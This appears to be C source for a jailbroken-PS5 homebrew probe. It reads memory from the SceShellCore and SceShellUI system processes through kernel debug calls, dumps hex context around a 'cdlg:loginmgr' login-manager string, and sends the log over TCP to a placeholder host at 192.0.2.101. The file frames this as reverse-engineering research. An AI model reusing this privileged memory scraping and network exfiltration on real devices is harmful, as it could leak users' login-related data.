// Read-only login route context/reference probe. Expect the route map to be live.
#include <ps5/kernel.h>
#include <ps5/mdbg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <netinet/in.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/sysctl.h>
#include <sys/user.h>

static FILE *log;
static pid_t find_pid(const char *name) {
    int mib[4] = { CTL_KERN, KERN_PROC, KERN_PROC_PROC, 0 };
    size_t len = 0;
    if (sysctl(mib, 4, NULL, &len, NULL, 0) || !len) return -1;
    len += len / 4;
    uint8_t *entries = malloc(len);
    if (!entries) return -1;
    pid_t result = -1;
    if (sysctl(mib, 4, entries, &len, NULL, 0) == 0) {
        for (size_t off = 0; off + sizeof(struct kinfo_proc) <= len;) {
            struct kinfo_proc *p = (struct kinfo_proc *)(entries + off);
            if (p->ki_structsize <= 0) break;
            if (!strcmp(p->ki_comm, name)) { result = p->ki_pid; break; }
            off += (size_t)p->ki_structsize;
        }
    }
    free(entries);
    return result;
}
static int rd(pid_t pid, uint64_t address, void *out, size_t size) {
    if (mdbg_copyout(pid, (intptr_t)address, out, size) == 0) return 1;
    return kernel_proc_copyout(pid, (intptr_t)address, out, size) == 0;
}
static void hex_context(pid_t pid, uint64_t address) {
    uint8_t bytes[512];
    uint64_t start = address - 256;
    if (!rd(pid, start, bytes, sizeof(bytes))) return;
    for (size_t i = 0; i < sizeof(bytes); i += 16) {
        fprintf(log, "    0x%llx:", (unsigned long long)(start + i));
        for (size_t j = 0; j < 16; j++) fprintf(log, " %02x", bytes[i + j]);
        fprintf(log, "  ");
        for (size_t j = 0; j < 16; j++) {
            unsigned char c = bytes[i + j];
            fputc(c >= 0x20 && c <= 0x7e ? c : '.', log);
        }
        fputc('\n', log);
    }
}
static void scan(pid_t pid, const char *name) {
    static const char needle[] = "cdlg:loginmgr";
    enum { CHUNK = 16384, OVERLAP = 15, MAX_MAP = 64 * 1024 * 1024 };
    int mib[4] = { CTL_KERN, KERN_PROC, KERN_PROC_VMMAP, pid };
    size_t len = 0;
    if (sysctl(mib, 4, NULL, &len, NULL, 0) || !len) return;
    len += len / 4;
    uint8_t *maps = malloc(len), *window = malloc(CHUNK + OVERLAP);
    if (!maps || !window) { free(window); free(maps); return; }
    size_t scanned = 0;
    if (sysctl(mib, 4, maps, &len, NULL, 0) == 0) {
        for (size_t off = 0; off + sizeof(struct kinfo_vmentry) <= len;) {
            struct kinfo_vmentry *map = (struct kinfo_vmentry *)(maps + off);
            if (map->kve_structsize <= 0) break;
            uint64_t start = map->kve_start, end = map->kve_end;
            size_t size = end > start && end - start <= MAX_MAP ? (size_t)(end - start) : 0;
            int eligible = map->kve_path[0] ||
                (!(map->kve_protection & KVME_PROT_EXEC) && size <= 16 * 1024 * 1024);
            if (size && eligible && scanned < 256 * 1024 * 1024 &&
                (map->kve_protection & KVME_PROT_READ)) {
                scanned += size;
                for (size_t pos = 0; pos < size;) {
                    size_t amount = size - pos < CHUNK + OVERLAP ? size - pos : CHUNK + OVERLAP;
                    if (!rd(pid, start + pos, window, amount)) break;
                    for (size_t i = 0; i + sizeof(needle) - 1 <= amount && i < CHUNK; i++) {
                        if (memcmp(window + i, needle, sizeof(needle) - 1)) continue;
                        uint64_t found = start + pos + i;
                        fprintf(log, "%s pid=%d route=0x%llx map=0x%llx offset=0x%llx protection=0x%x path=%s\n",
                            name, (int)pid, (unsigned long long)found,
                            (unsigned long long)start, (unsigned long long)map->kve_offset,
                            map->kve_protection, map->kve_path);
                        hex_context(pid, found);
                    }
                    pos += CHUNK;
                }
            }
            off += (size_t)map->kve_structsize;
        }
    }
    free(window);
    free(maps);
}
static void report(void) {
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) return;
    struct sockaddr_in peer;
    memset(&peer, 0, sizeof(peer));
    peer.sin_family = AF_INET;
    peer.sin_port = htons(9099);
    peer.sin_addr.s_addr = inet_addr("192.0.2.101");
    if (connect(fd, (struct sockaddr *)&peer, sizeof(peer)) == 0) {
        log = fopen("/data/freedom/login_reference_probe.log", "r");
        if (log) {
            char buffer[512];
            size_t count;
            while ((count = fread(buffer, 1, sizeof(buffer), log)) != 0)
                (void)send(fd, buffer, count, 0);
            fclose(log);
        }
    }
    close(fd);
}
int main(void) {
    if (((kernel_get_fw_version() >> 16) & 0xffffU) != 0x1360U) {
        fprintf(stderr, "Freedom: unsupported firmware - 13.60 required\n");
        return 1;
    }
    mkdir("/data/freedom", 0700);
    log = fopen("/data/freedom/login_reference_probe.log", "w");
    if (!log) return 2;
    setvbuf(log, NULL, _IONBF, 0);
    scan(find_pid("SceShellCore"), "SceShellCore");
    scan(find_pid("SceShellUI"), "SceShellUI");
    fclose(log);
    report();
    return 0;
}
